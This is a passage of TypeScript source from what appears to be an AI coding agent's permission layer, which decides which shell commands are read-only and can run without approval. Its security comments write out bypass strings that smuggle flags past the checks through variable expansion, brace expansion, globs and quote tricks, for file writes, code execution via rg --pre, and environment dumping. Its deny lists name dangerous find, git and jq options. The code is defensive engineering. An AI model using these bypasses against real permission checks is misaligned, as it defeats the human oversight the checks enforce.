      '-Z': 'none',
      '--context': 'none',
      '-z': 'none',
      '--contexts': 'none',
      // SECURITY: -N/--net EXCLUDED — performs setns(), unshare(), mount(), umount()
      // to switch network namespace. While isolated to forked process, too invasive.
      '-b': 'none',
      '--bpf': 'none',
      '-E': 'none',
      '--events': 'none',
      '-H': 'none',
      '--no-header': 'none',
      '-O': 'none',
      '--oneline': 'none',
      '--tipcinfo': 'none',
      '--tos': 'none',
      '--cgroup': 'none',
      '--inet-sockopt': 'none',
      // SECURITY: -K/--kill EXCLUDED — forcibly closes sockets
      // SECURITY: -D/--diag EXCLUDED — dumps raw TCP data to a file
      // SECURITY: -F/--filter EXCLUDED — reads filter expressions from a file
    },
    additionalCommandIsDangerousCallback: (_rawCommand, args) => {
      const keywordRe =
        /^(dst|src|dport|sport|and|or|not|eq|ne|ge|le|gt|lt|autobound|state|exclude|dev|fwmark|cgroup)$/
      // Keywords whose next word is a value
      const valueKeywordRe = /^(state|exclude|dport|sport|dev|fwmark|cgroup)$/
      const valueFlagRe = /^(-f|--family|-A|--query|--socket)$/
      const filterArgs: string[] = []
      let optionsEnded = false
      for (let i = 0; i < args.length; i++) {
        const arg = args[i]!
        if (!optionsEnded && arg === '--') {
          optionsEnded = true
          continue
        }
        if (!optionsEnded && arg.startsWith('-')) {
          if (valueFlagRe.test(arg)) i++
          continue
        }
        filterArgs.push(arg)
      }
      const words = filterArgs
        .join(' ')
        .split(/[\s()=!<>&|,]+/)
        .filter(Boolean)
      let isValue = false
      for (const word of words) {
        if (isValue) {
          isValue = false
          continue
        }
        if (keywordRe.test(word)) {
          isValue = valueKeywordRe.test(word)
          continue
        }
        // A letter past f, or a-f letters with a dot or without a colon
        if (
          /[g-zG-Z]/.test(word) ||
          (/[a-fA-F]/.test(word) &&
            (word.includes('.') || !word.includes(':')))
        ) {
          return true
        }
      }
      return false
    },
  },

  // fd/fdfind — fast file finder (fd-find). Read-only search tool.
  // SECURITY: -x/--exec (execute command per result) and -X/--exec-batch
  // (execute command with all results) are deliberately excluded.
  fd: { safeFlags: { ...FD_SAFE_FLAGS } },
  // fdfind is the Debian/Ubuntu package name for fd — same binary, same flags
  fdfind: { safeFlags: { ...FD_SAFE_FLAGS } },

  ...PYRIGHT_READ_ONLY_COMMANDS,
  ...DOCKER_READ_ONLY_COMMANDS,

  // test — conditional evaluation (file checks, comparisons)
  test: {
    respectsDoubleDash: false,
    safeFlags: {
      '-b': 'string',
      '-c': 'string',
      '-d': 'string',
      '-e': 'string',
      '-f': 'string',
      '-g': 'string',
      '-G': 'string',
      '-h': 'string',
      '-k': 'string',
      '-L': 'string',
      '-N': 'string',
      '-O': 'string',
      '-p': 'string',
      '-r': 'string',
      '-s': 'string',
      '-S': 'string',
      '-t': 'string',
      '-u': 'string',
      '-w': 'string',
      '-x': 'string',
      '-z': 'string',
      '-n': 'string',
      '-eq': 'string',
      '-ne': 'string',
      '-lt': 'string',
      '-le': 'string',
      '-gt': 'string',
      '-ge': 'string',
      '-nt': 'string',
      '-ot': 'string',
      '-ef': 'string',
    },
    additionalCommandIsDangerousCallback: (
      _rawCommand: string,
      args: string[],
    ) => {
      if (
        args.some(
          a =>
            a === '-v' || a === '-R' || a === '-a' || a === '-o' || /\[/.test(a),
        )
      ) {
        return true
      }
      // Operands of -t and of arithmetic comparisons must be integer literals
      for (let i = 0; i < args.length; i++) {
        if (TEST_ARITH_CMP_OPS.has(args[i]!)) {
          for (const operand of [args[i - 1], args[i + 1]]) {
            if (operand !== undefined && !INTEGER_LITERAL_RE.test(operand)) {
              return true
            }
          }
        }
        if (args[i] === '-t') {
          const operand = args[i + 1]
          if (operand !== undefined && !INTEGER_LITERAL_RE.test(operand)) {
            return true
          }
        }
      }
      return false
    },
  },
}

// gh commands are ant-only since they make network requests, which goes against
// the read-only validation principle of no network access
const ANT_ONLY_COMMAND_ALLOWLIST: Record<string, CommandConfig> = {
  // All gh read-only commands from shared validation map
  ...GH_READ_ONLY_COMMANDS,
  // aki — Anthropic internal knowledge-base search CLI.
  // Network read-only (same policy as gh). --audit-csv omitted: writes to disk.
  aki: {
    safeFlags: {
      '-h': 'none',
      '--help': 'none',
      '-k': 'none',
      '--keyword': 'none',
      '-s': 'none',
      '--semantic': 'none',
      '--no-adaptive': 'none',
      '-n': 'number',
      '--limit': 'number',
      '-o': 'number',
      '--offset': 'number',
      '--source': 'string',
      '--exclude-source': 'string',
      '-a': 'string',
      '--after': 'string',
      '-b': 'string',
      '--before': 'string',
      '--collection': 'string',
      '--drive': 'string',
      '--folder': 'string',
      '--descendants': 'none',
      '-m': 'string',
      '--meta': 'string',
      '-t': 'string',
      '--threshold': 'string',
      '--kw-weight': 'string',
      '--sem-weight': 'string',
      '-j': 'none',
      '--json': 'none',
      '-c': 'none',
      '--chunk': 'none',
      '--preview': 'none',
      '-d': 'none',
      '--full-doc': 'none',
      '-v': 'none',
      '--verbose': 'none',
      '--stats': 'none',
      '-S': 'number',
      '--summarize': 'number',
      '--explain': 'none',
      '--examine': 'string',
      '--url': 'string',
      '--multi-turn': 'number',
      '--multi-turn-model': 'string',
      '--multi-turn-context': 'string',
      '--no-rerank': 'none',
      '--audit': 'none',
      '--local': 'none',
      '--staging': 'none',
    },
  },
}

function getCommandAllowlist(): Record<string, CommandConfig> {
  let allowlist: Record<string, CommandConfig> = COMMAND_ALLOWLIST
  // On Windows, xargs can be used as a data-to-code bridge: if a file contains
  // a UNC path, `cat file | xargs cat` feeds that path to cat, triggering SMB
  // resolution. Since the UNC path is in file contents (not the command string),
  // regex-based detection cannot catch this.
  if (getPlatform() === 'windows') {
    const { xargs: _, ...rest } = allowlist
    allowlist = rest
  }
  if (process.env.USER_TYPE === 'ant') {
    return { ...allowlist, ...ANT_ONLY_COMMAND_ALLOWLIST }
  }
  return allowlist
}

/**
 * Commands that are safe to use as xargs targets for auto-approval.
 *
 * SECURITY: Only add a command to this list if it has NO flags that can:
 * 1. Write to files (e.g., find's -fprint, sed's -i)
 * 2. Execute code (e.g., find's -exec, awk's system(), perl's -e)
 * 3. Make network requests
 *
 * These commands must be purely read-only utilities. When xargs uses one of
 * these as a target, we stop validating flags after the target command
 * (see the `break` in isCommandSafeViaFlagParsing), so the command itself
 * must not have ANY dangerous flags, not just a safe subset.
 *
 * Each command was verified by checking its man page for dangerous capabilities.
 */
const SAFE_TARGET_COMMANDS_FOR_XARGS = [
  'echo', // Output only, no dangerous flags
  'printf', // xargs runs /usr/bin/printf (binary), not bash builtin — no -v support
  'wc', // Read-only counting, no dangerous flags
  'grep', // Read-only search, no dangerous flags
  'egrep', // Same safe flags as grep
  'fgrep', // Same safe flags as grep
  'head', // Read-only, no dangerous flags
  'tail', // Read-only (including -f follow), no dangerous flags
]

/**
 * Unified command validation function that replaces individual validator functions.
 * Uses declarative configuration from COMMAND_ALLOWLIST to validate commands and their flags.
 * Handles combined flags, argument validation, and shell quoting bypass detection.
 */
export function isCommandSafeViaFlagParsing(command: string): boolean {
  // Parse the command into argv via the bash AST (quotes resolved). Breaking
  // compound commands into their constituent parts is handled upstream of
  // this function.
  const tokens = parseCommandArgv(command)

  if (tokens.length === 0) {
    return false
  }

  // Find matching command configuration
  let commandConfig: CommandConfig | undefined
  let commandTokens: number = 0

  // Check for multi-word commands first (e.g., "git diff", "git stash list")
  const allowlist = getCommandAllowlist()
  for (const [cmdPattern] of Object.entries(allowlist)) {
    const cmdTokens = cmdPattern.split(' ')
    if (tokens.length >= cmdTokens.length) {
      let matches = true
      for (let i = 0; i < cmdTokens.length; i++) {
        if (tokens[i] !== cmdTokens[i]) {
          matches = false
          break
        }
      }
      if (matches) {
        commandConfig = allowlist[cmdPattern]
        commandTokens = cmdTokens.length
        break
      }
    }
  }

  if (!commandConfig) {
    return false // Command not in allowlist
  }

  // Special handling for git ls-remote: reject -o/--server-option and every
  // positional argument, which could name where to send data
  if (tokens[0] === 'git' && tokens[1] === 'ls-remote') {
    // -o/--server-option sends arbitrary strings to the remote server
    if (
      tokens.some(
        t =>
          t === '-o' ||
          t === '--server-option' ||
          t.startsWith('--server-option='),
      )
    ) {
      return false
    }
    // A remote name or URL, anything after --, and a lone - are all rejected
    let optionsEnded = false
    for (let i = 2; i < tokens.length; i++) {
      const token = tokens[i]
      if (!token) continue
      if (!optionsEnded && token === '--') {
        optionsEnded = true
        continue
      }
      if (optionsEnded || token === '-' || !token.startsWith('-')) {
        return false
      }
    }
  }

  // SECURITY: Reject ANY token containing `$` (variable expansion). The
  // `env => \`$${env}\`` callback at line 825 preserves `$VAR` as LITERAL TEXT
  // in tokens, but bash expands it at runtime (unset vars → empty string).
  // This parser differential defeats BOTH validateFlags and callbacks:
  //
  //   (1) `$VAR`-prefix defeats validateFlags `startsWith('-')` check:
  //       `git diff "$Z--output=/tmp/pwned"` → token `$Z--output=/tmp/pwned`
  //       (starts with `$`) falls through as positional at ~:1730. Bash runs
  //       `git diff --output=/tmp/pwned`. ARBITRARY FILE WRITE, zero perms.
  //
  //   (2) `$VAR`-prefix → RCE via `rg --pre`:
  //       `rg . "$Z--pre=bash" FILE` → executes `bash FILE`. rg's config has
  //       no regex and no callback. SINGLE-STEP ARBITRARY CODE EXECUTION.
  //
  //   (3) `$VAR`-infix defeats additionalCommandIsDangerousCallback regex:
  //       `ps ax"$Z"e` → token `ax$Ze`. The ps callback regex
  //       `/^[a-zA-Z]*e[a-zA-Z]*$/` fails on `$` → "not dangerous". Bash runs
  //       `ps axe` → env vars for all processes. A fix limited to `$`-PREFIXED
  //       tokens would NOT close this.
  //
  // We check ALL tokens after the command prefix. Any `$` means we cannot
  // determine the runtime token value, so we cannot verify read-only safety.
  // This check must run BEFORE validateFlags and BEFORE callbacks.
  for (let i = commandTokens; i < tokens.length; i++) {
    const token = tokens[i]
    if (!token) continue
    // Reject any token containing $ (variable expansion)
    if (token.includes('$')) {
      return false
    }
    // Reject tokens with BOTH `{` and `,` (brace expansion obfuscation).
    // `git diff {@'{'0},--output=/tmp/pwned}` → shell-quote strips quotes
    // → token `{@{0},--output=/tmp/pwned}` has `{` + `,` → brace expansion.
    // This is defense-in-depth with validateBraceExpansion in bashSecurity.ts.
    // We require BOTH `{` and `,` to avoid false positives on legitimate
    // patterns: `stash@{0}` (git ref, has `{` no `,`), `{{.State}}` (Go
    // template, no `,`), `prefix-{}-suffix` (xargs, no `,`). Sequence form
    // `{1..5}` also needs checking (has `{` + `..`).
    if (token.includes('{') && (token.includes(',') || token.includes('..'))) {
      return false
    }
  }

  // Validate flags starting after the command tokens
  if (
    !validateFlags(tokens, commandTokens, commandConfig, {
      commandName: tokens[0],
      rawCommand: command,
      xargsTargetCommands:
        tokens[0] === 'xargs' ? SAFE_TARGET_COMMANDS_FOR_XARGS : undefined,
    })
  ) {
    return false
  }

  if (commandConfig.regex && !commandConfig.regex.test(command)) {
    return false
  }
  if (!commandConfig.regex && /`/.test(command)) {
    return false
  }
  // Block newlines and carriage returns in grep/rg patterns as they can be used for injection
  if (
    !commandConfig.regex &&
    (tokens[0] === 'rg' ||
      tokens[0] === 'grep' ||
      tokens[0] === 'egrep' ||
      tokens[0] === 'fgrep') &&
    /[\n\r]/.test(command)
  ) {
    return false
  }
  if (
    commandConfig.additionalCommandIsDangerousCallback &&
    commandConfig.additionalCommandIsDangerousCallback(
      command,
      tokens.slice(commandTokens),
    )
  ) {
    return false
  }

  return true
}

/**
 * Creates a regex pattern that matches safe invocations of a command.
 *
 * The regex ensures commands are invoked safely by blocking:
 * - Shell metacharacters that could lead to command injection or redirection
 * - Command substitution via backticks or $()
 * - Variable expansion that could contain malicious payloads
 * - Environment variable assignment bypasses (command=value)
 *
 * @param command The command name (e.g., 'date', 'npm list', 'ip addr')
 * @returns RegExp that matches safe invocations of the command
 */
function makeRegexForSafeCommand(command: string): RegExp {
  // Create regex pattern: /^command(?:\s|$)[^<>()$`|{}&;\n\r]*$/
  return new RegExp(`^${command}(?:\\s|$)[^<>()$\`|{}&;\\n\\r]*$`)
}

// Simple commands that are safe for execution (converted to regex patterns using makeRegexForSafeCommand)
// WARNING: If you are adding new commands here, be very careful to ensure
// they are truly safe. This includes ensuring:
// 1. That they don't have any flags that allow file writing or command execution
// 2. Use makeRegexForSafeCommand() to ensure proper regex pattern creation
const READONLY_COMMANDS = [
  // Cross-platform commands from shared validation
  ...EXTERNAL_READONLY_COMMANDS,

  // Unix/bash-specific read-only commands (not shared because they don't exist in PowerShell)

  // Time and date
  'cal',
  'uptime',

  // File content viewing (relative paths handled separately)
  'cat',
  'head',
  'tail',
  'wc',
  'stat',
  'strings',
  'hexdump',
  'od',
  'nl',

  // System info
  'id',
  'uname',
  'free',
  'df',
  'du',
  'locale',
  'groups',
  'nproc',

  // Path information
  'basename',
  'dirname',
  'realpath',

  // Text processing
  'cut',
  'paste',
  'tr',
  'column',
  'tac', // Reverse cat — displays file contents in reverse line order
  'rev', // Reverse characters in each line
  'fold', // Wrap lines to specified width
  'expand', // Convert tabs to spaces
  'unexpand', // Convert spaces to tabs
  'fmt', // Simple text formatter — output to stdout only
  'comm', // Compare sorted files line by line
  'cmp', // Byte-by-byte file comparison
  'numfmt', // Number format conversion

  // Path information (additional)
  'readlink', // Resolve symlinks — displays target of symbolic link

  // File comparison
  'diff',

  // true and false, used to silence or create errors
  'true',
  'false',

  // Misc. safe commands
  'sleep',
  'which',
  'type',
  'expr', // Evaluate expressions (arithmetic, string matching)
  'seq', // Generate number sequences
  'tsort', // Topological sort
  'pr', // Paginate files for printing
]

// argv-level equivalents of READONLY_COMMAND_REGEXES, checked against the
// parsed argv (quotes resolved) before falling back to the regexes on raw text.
const READONLY_COMMAND_SET = new Set(READONLY_COMMANDS)
const MULTI_WORD_READONLY_COMMANDS = READONLY_COMMANDS.filter(c =>
  c.includes(' '),
)
// find flags that delete files, run commands, or write output files
const FIND_UNSAFE_FLAGS = new Set([
  '-delete',
  '-exec',
  '-execdir',
  '-ok',
  '-okdir',
  '-fprint',
  '-fprint0',
  '-fls',
  '-fprintf',
])
// find predicates that take a value; isArgvReadOnly skips the value when
// scanning for FIND_UNSAFE_FLAGS
const FIND_PREDICATES_WITH_VALUE = FIND_OPERAND_FLAGS
// Read-only only when run without arguments
const NO_ARG_READONLY_COMMANDS = new Set(['pwd', 'whoami', 'alias'])
// Read-only only as these exact argv (e.g. `node -v --run x` runs a script)
const EXACT_READONLY_ARGVS = [
  ['claude', '-h'],
  ['claude', '--help'],
  ['node', '-v'],
  ['node', '--version'],
  ['python', '--version'],
  ['python3', '--version'],
  ['ip', 'addr'],
]

/**
 * Decides read-only status from a parsed argv. Returns null when the argv
 * alone can't decide — the caller then falls back to isCommandReadOnly on the
 * raw text (flag-parsing allowlist + READONLY_COMMAND_REGEXES).
 */
function isArgvReadOnly(argv: string[]): boolean | null {
  if (argv.length === 0) return false
  const name = argv[0]!
  if (NO_ARG_READONLY_COMMANDS.has(name)) return argv.length === 1
  for (const exact of EXACT_READONLY_ARGVS) {
    if (argv.length === exact.length && argv.every((a, i) => a === exact[i])) {
      return true
    }
  }
  if (READONLY_COMMAND_SET.has(name)) return true
  for (const multi of MULTI_WORD_READONLY_COMMANDS) {
    const words = multi.split(' ')
    if (argv.length >= words.length && words.every((w, i) => argv[i] === w)) {
      // docker pointed at another daemon, or runtime-determined arguments
      if (
        words[0] === 'docker' &&
        (hasDockerDaemonFlag(argv) ||
          argv.slice(words.length).some(containsAnyPlaceholder))
      ) {
        return false
      }
      return true
    }
  }
  if (name === 'echo') return true
  const numericLiteralRe =
    /^[-+]?(0[xX][0-9a-fA-F]+|[0-9]+#[0-9a-zA-Z]+|[0-9]*\.?[0-9]+([eE][-+]?[0-9]+)?)$/
  if (name === 'printf') {
    // Read-only only with no option but `--`, a format without placeholders or
    // `$`, with no octal or hex escape inside a conversion and no `\u` / `\U`
    // anywhere, and numeric literals for every argument when the format has
    // numeric or `*` conversions
    if (argv[1]?.startsWith('-') && argv[1] !== '--') return false
    const formatIndex = argv[1] === '--' ? 2 : 1
    const format = argv[formatIndex] ?? ''
    if (containsAnyPlaceholder(format)) return false
    if (format.includes('$')) return false
    const conversions = format.replace(/%%/g, '')
    if (
      /%[^%a-zA-Z]*(?:hh|ll|[lLhqjzZt])?\\[0-7xX]/.test(conversions) ||
      /\\[uU]/.test(conversions)
    ) {
      return false
    }
    if (
      /%[-+ 0#']*[0-9.*]*(?:hh|ll|[lLhqjzZt])?[diouxXeEfFgGaAn]/.test(
        conversions,
      ) ||
      /%[^%a-zA-Z]*\*/.test(conversions)
    ) {
      for (let i = formatIndex + 1; i < argv.length; i++) {
        const value = argv[i]!
        if (
          value.includes('[') ||
          value.includes('`') ||
          value.includes('$(') ||
          containsAnyPlaceholder(value) ||
          !numericLiteralRe.test(value)
        ) {
          return false
        }
      }
    }
    return true
  }
  if (name === '[[') {
    // Not read-only when the operand of -v / -R / -t contains `[` or is
    // runtime-determined, or when the operand of -t or either operand of an
    // arithmetic comparison (TEST_ARITH_CMP_OPS) is not an integer literal
    for (let i = 1; i < argv.length; i++) {
      const arg = argv[i]!
      const next = argv[i + 1]
      if (
        (arg === '-v' || arg === '-R' || arg === '-t') &&
        next !== undefined &&
        (next.includes('[') || containsAnyPlaceholder(next))
      ) {
        return false
      }
      if (
        arg === '-t' &&
        next !== undefined &&
        !INTEGER_LITERAL_RE.test(next)
      ) {
        return false
      }
      if (TEST_ARITH_CMP_OPS.has(arg)) {
        for (const operand of [argv[i - 1], argv[i + 1]]) {
          if (
            operand !== undefined &&
            (operand.includes('[') || !INTEGER_LITERAL_RE.test(operand))
          ) {
            return false
          }
        }
      }
    }
    return true
  }
  if (name === 'ls') return true
  if (name === 'cd') return argv.length <= 2
  if (name === 'find') {
    for (let i = 1; i < argv.length; i++) {
      const arg = argv[i]!
      if (FIND_PREDICATES_WITH_VALUE.has(arg) || FIND_NEWER_XY_RE.test(arg)) {
        i++
        continue
      }
      if (FIND_UNSAFE_FLAGS.has(arg)) return false
      if (containsAnyPlaceholder(arg)) return false
    }
    return true
  }
  if (name === 'history') {
    return argv.length === 1 || (argv.length === 2 && /^\d+$/.test(argv[1]!))
  }
  if (name === 'arch') {
    return (
      argv.length === 1 ||
      (argv.length === 2 && (argv[1] === '-h' || argv[1] === '--help'))
    )
  }
  if (name === 'ifconfig') {
    return argv.length === 1 || (argv.length === 2 && /^[a-zA-Z]/.test(argv[1]!))
  }
  return null
}

// Complex commands that require custom regex patterns
// Warning: If possible, avoid adding new regexes here and prefer using COMMAND_ALLOWLIST
// instead. This allowlist-based approach to CLI flags is more secure and avoids
// vulns coming from gnu getopt_long.
const READONLY_COMMAND_REGEXES = new Set([
  // Convert simple commands to regex patterns using makeRegexForSafeCommand
  ...READONLY_COMMANDS.map(makeRegexForSafeCommand),

  // Echo that doesn't execute commands or use variables
  // Allow newlines in single quotes (safe) but not in double quotes (could be dangerous with variable expansion)
  // Also allow optional 2>&1 stderr redirection at the end
  /^echo(?:\s+(?:'[^']*'|"[^"$<>\n\r]*"|[^|;&`$(){}><#\\!"'\s]+))*(?:\s+2>&1)?\s*$/,

  // Claude CLI help
  /^claude -h$/,
  /^claude --help$/,

  // Git readonly commands are now handled via COMMAND_ALLOWLIST with explicit flag validation
  // (git status, git blame, git ls-files, git config --get, git remote, git tag, git branch)

  /^uniq(?:\s+(?:-[a-zA-Z]+|--[a-zA-Z-]+(?:=\S+)?|-[fsw]\s+\d+))*(?:\s|$)\s*$/, // Only allow flags, no input/output files

  // System info
  /^pwd$/,
  /^whoami$/,
  // env and printenv removed - could expose sensitive environment variables

  // Development tools version checking - exact match only, no suffix allowed.
  // SECURITY: `node -v --run <task>` would execute package.json scripts because
  // Node processes --run before -v. Python/python3 --version are also anchored
  // for defense-in-depth. These were previously in EXTERNAL_READONLY_COMMANDS which
  // flows through makeRegexForSafeCommand and permits arbitrary suffixes.
  /^node -v$/,
  /^node --version$/,
  /^python --version$/,
  /^python3 --version$/,

  // Misc. safe commands
  // tree command moved to COMMAND_ALLOWLIST for proper flag validation (blocks -o/--output)
  /^history(?:\s+\d+)?\s*$/, // Only allow bare history or history with numeric argument - prevents file writing
  /^alias$/,
  /^arch(?:\s+(?:--help|-h))?\s*$/, // Only allow arch with help flags or no arguments

  // Network commands - only allow exact commands with no arguments to prevent network manipulation
  /^ip addr$/, // Only allow "ip addr" with no additional arguments
  /^ifconfig(?:\s+[a-zA-Z][a-zA-Z0-9_-]*)?\s*$/, // Allow ifconfig with interface name only (must start with letter)

  // JSON processing with jq - allow with inline filters and file arguments
  // File arguments are validated separately by pathValidation.ts
  // Allow pipes and complex expressions within quotes but prevent dangerous flags
  // Block command substitution - backticks are dangerous even in single quotes for jq
  // Block -f/--from-file, --rawfile, --slurpfile (read files into jq), --run-tests, -L/--library-path (load executable modules)
  // Block 'env' builtin and '$ENV' object which can access environment variables (defense in depth)
  /^jq(?!\s+.*(?:-f\b|--from-file|--rawfile|--slurpfile|--run-tests|-L\b|--library-path|\benv\b|\$ENV\b))(?:\s+(?:-[a-zA-Z]+|--[a-zA-Z-]+(?:=\S+)?))*(?:\s+'[^'`]*'|\s+"[^"`]*"|\s+[^-\s'"][^\s]*)+\s*$/,

  // Path commands (path validation ensures they're allowed)
  // cd command - allows changing to directories
  /^cd(?:\s+(?:'[^']*'|"[^"]*"|[^\s;|&`$(){}><#\\]+))?$/,
  // ls command - allows listing directories
  /^ls(?:\s+[^<>()$`|{}&;\n\r]*)?$/,
  // find command - blocks dangerous flags
  // Allow escaped parentheses \( and \) for grouping, but block unescaped ones
  // NOTE: \\[()] must come BEFORE the character class to ensure \( is matched as an escaped paren,
  // not as backslash + paren (which would fail since paren is excluded from the character class)
  /^find(?:\s+(?:\\[()]|(?!-delete\b|-exec\b|-execdir\b|-ok\b|-okdir\b|-fprint0?\b|-fls\b|-fprintf\b)[^<>()$`|{}&;\n\r\s]|\s)+)?$/,
])

/**
 * Checks if a command contains glob characters (?, *, or a `[` followed by `]`
 * within the same word) or expandable `$` variables OUTSIDE the quote
 * contexts where bash would treat them as literal.
 * These could expand to bypass our regex-based security checks.
 *
 * Glob examples:
 * - `python *` could expand to `python --help` if a file named `--help` exists
 * - `find ./ -?xec` could expand to `find ./ -exec` if such a file exists
 * Globs are literal inside BOTH single and double quotes.
 *
 * Variable expansion examples:
 * - `uniq --skip-chars=0$_` → `$_` expands to last arg of previous command;
 *   with IFS word splitting, this smuggles positional args past "flags-only"
 *   regexes. `echo " /etc/passwd /tmp/x"; uniq --skip-chars=0$_` → FILE WRITE.
 * - `cd "$HOME"` → double-quoted `$HOME` expands at runtime.
 * Variables are literal ONLY inside single quotes; they expand inside double
 * quotes and unquoted.
 *
 * The `$` check guards the READONLY_COMMAND_REGEXES fallback path. The `$`
 * token check in isCommandSafeViaFlagParsing only covers COMMAND_ALLOWLIST
 * commands; hand-written regexes like uniq's `\S+` and cd's `"[^"]*"` allow `$`.
 * Matches `$` followed by `[A-Za-z_@*#?!$0-9-]` covering `$VAR`, `$_`, `$@`,
 * `$*`, `$#`, `$?`, `$!`, `$$`, `$-`, `$0`-`$9`. Does NOT match `${` or `$(` —
 * those are caught by COMMAND_SUBSTITUTION_PATTERNS in bashSecurity.ts.
 *
 * @param command The command string to check
 * @returns 'variable' if the command contains an expandable `$`, otherwise
 *          'glob' if it contains an unquoted glob, otherwise false
 */
function containsUnquotedExpansion(
  command: string,
): 'variable' | 'glob' | false {
  // Track quote state to avoid false positives for patterns inside quoted strings
  let inSingleQuote = false
  let inDoubleQuote = false
  let escaped = false
  let hasGlob = false
  // An unquoted `[` seen earlier in the current word
  let openBracketInWord = false
  // Whether the next character starts a word (a `#` there starts a comment)
  let atWordStart = true

  for (let i = 0; i < command.length; i++) {
    const currentChar = command[i]

    // Handle escape sequences
    if (escaped) {
      escaped = false
      atWordStart = false
      continue
    }

    // SECURITY: Only treat backslash as escape OUTSIDE single quotes. In bash,
    // `\` inside `'...'` is LITERAL — it does not escape the next character.
    // Without this guard, `'\'` desyncs the quote tracker: the `\` sets
    // escaped=true, then the closing `'` is consumed by the escaped-skip
    // instead of toggling inSingleQuote. Parser stays in single-quote
    // mode for the rest of the command, missing ALL subsequent expansions.
    // Example: `ls '\' *` — bash sees glob `*`, but desynced parser thinks
    // `*` is inside quotes → returns false (glob NOT detected).
    // Defense-in-depth: hasShellQuoteSingleQuoteBug catches `'\'` patterns
    // before this function is reached, but we fix the tracker anyway for
    // consistency with the correct implementations in bashSecurity.ts.
    if (currentChar === '\\' && !inSingleQuote) {
      // A line continuation is skipped whole and leaves the word-start state as
      // it is
      if (command[i + 1] === '\n') {
        i++
        continue
      }
      escaped = true
      continue
    }

    // A comment runs to the end of the line
    if (
      currentChar === '#' &&
      atWordStart &&
      !inSingleQuote &&
      !inDoubleQuote
    ) {
      while (i < command.length && command[i] !== '\n') i++
      atWordStart = true
      continue
    }

    // Update quote state
    if (currentChar === "'" && !inDoubleQuote) {
      inSingleQuote = !inSingleQuote
      atWordStart = false
      continue
    }

    if (currentChar === '"' && !inSingleQuote) {
      inDoubleQuote = !inDoubleQuote
      atWordStart = false
      continue
    }

    // Inside single quotes: everything is literal. Skip.
    if (inSingleQuote) {
      continue
    }

    // Check `$` followed by variable-name or special-parameter character.
    // `$` expands inside double quotes AND unquoted (only SQ makes it literal).
    if (currentChar === '$') {
      const next = command[i + 1]
      if (next && /[A-Za-z_@*#?!$0-9-]/.test(next)) {
        return 'variable'
      }
    }

    // Globs are literal inside double quotes too. Only check unquoted.
    if (inDoubleQuote) {
      continue
    }

    // Whitespace and shell operators end the current word.
    if (
      currentChar === ' ' ||
      currentChar === '\t' ||
      currentChar === '\n' ||
      currentChar === '|' ||
      currentChar === '&' ||
      currentChar === ';' ||
      currentChar === '(' ||
      currentChar === ')' ||
      currentChar === '<' ||
      currentChar === '>'
    ) {
      openBracketInWord = false
      atWordStart = true
      continue
    }
    atWordStart = false

    // Check for glob characters outside all quotes.
    // These could expand to anything, including dangerous flags.
    // `[` alone is not a glob; `[...]` within one word is.
    if (currentChar === '?' || currentChar === '*') {
      hasGlob = true
      continue
    }
    if (currentChar === '[') {
      openBracketInWord = true
      continue
    }
    if (currentChar === ']' && openBracketInWord) hasGlob = true
  }

  return hasGlob ? 'glob' : false
}

// Commands treated as read-only when their arguments contain glob characters
const GLOB_READONLY_COMMANDS = new Set([
  'ls',
  'cat',
  'head',
  'tail',
  'wc',
  'stat',
  'grep',
  'egrep',
  'fgrep',
  'diff',
  'du',
  'df',
  'echo',
  'strings',
  'hexdump',
  'od',
  'nl',
  'cut',
  'column',
  'tr',
  'tac',
  'rev',
  'cmp',
  'basename',
  'dirname',
  'realpath',
  'readlink',
  'sha256sum',
  'sha1sum',
  'md5sum',
  'cd',
])

/**
 * Checks if a single command string is read-only based on READONLY_COMMAND_REGEXES.
 * Internal helper function that validates individual commands.
 *
 * @param command The command string to check
 * @returns true if the command is read-only
 */
function isCommandReadOnly(command: string): boolean {
  // Handle common stderr-to-stdout redirection pattern
  // This handles both "command 2>&1" at the end of a full command
  // and "command 2>&1" as part of a pipeline component
  let testCommand = command.trim()
  if (testCommand.endsWith(' 2>&1')) {
    // Remove the stderr redirection for pattern matching
    testCommand = testCommand.slice(0, -5).trim()
  }

  // Check for Windows UNC paths that could be vulnerable to WebDAV attacks
  // Do this early to prevent any command with UNC paths from being marked as read-only
  if (containsVulnerableUncPath(testCommand)) {
    return false
  }

  // Check for expandable `$` variables that could bypass our regex-based
  // security checks. We can't know what these expand to at runtime, so we
  // can't verify the command is read-only.
  //
  // Variables: `uniq --skip-chars=0$_` — bash expands `$_` at runtime to the
  // last arg of the previous command. With IFS word splitting, this smuggles
  // positional args past "flags-only" regexes like uniq's `\S+`. The `$` token
  // check inside isCommandSafeViaFlagParsing only covers COMMAND_ALLOWLIST
  // commands; hand-written regexes in READONLY_COMMAND_REGEXES (uniq, jq, cd)
  // have no such guard. See containsUnquotedExpansion for full analysis.
  if (containsUnquotedExpansion(testCommand) === 'variable') {
    return false
  }

  // Tools like git allow `--upload-pack=cmd` to be abbreviated as `--up=cmd`
  // Regex filters can be bypassed, so we use strict allowlist validation instead.
  // This requires defining a set of known safe flags. Claude can help with this,
  // but please look over it to ensure it didn't add any flags that allow file writes
  // code execution, or network requests.
  if (isCommandSafeViaFlagParsing(testCommand)) {
    return true
  }

  for (const regex of READONLY_COMMAND_REGEXES) {
    if (regex.test(testCommand)) {
      // find actions that delete files, run commands, or write output files.
      // Checked with quotes and backslashes removed.
      if (testCommand.startsWith('find')) {
        const unquoted = testCommand.replace(/['"\\]/g, '')
        if (
          /-delete\b|-exec\b|-execdir\b|-ok\b|-okdir\b|-fprint0?\b|-fls\b|-fprintf\b/.test(
            unquoted,
          )
        ) {
          return false
        }
      }
      // Prevent git commands with -c flag to avoid config options that can lead to code execution
      // The -c flag allows setting arbitrary git config values inline, including dangerous ones like
      // core.fsmonitor, diff.external, core.gitProxy, etc. that can execute arbitrary commands
      // Check for -c preceded by whitespace and followed by whitespace or equals
      // Using regex to catch spaces, tabs, and other whitespace (not part of other flags like --cached)
      if (testCommand.includes('git') && /\s-c[\s=]/.test(testCommand)) {
        return false
      }

      // Prevent git commands with --exec-path flag to avoid path manipulation that can lead to code execution
      // The --exec-path flag allows overriding the directory where git looks for executables
      if (
        testCommand.includes('git') &&
        /\s--exec-path[\s=]/.test(testCommand)
      ) {
        return false
      }

      // Prevent git commands with --config-env flag to avoid config injection via environment variables
      // The --config-env flag allows setting git config values from environment variables, which can be
      // just as dangerous as -c flag (e.g., core.fsmonitor, diff.external, core.gitProxy)
      if (
        testCommand.includes('git') &&
        /\s--config-env[\s=]/.test(testCommand)
      ) {
        return false
      }
      return true
    }
  }
  return false
}

/**
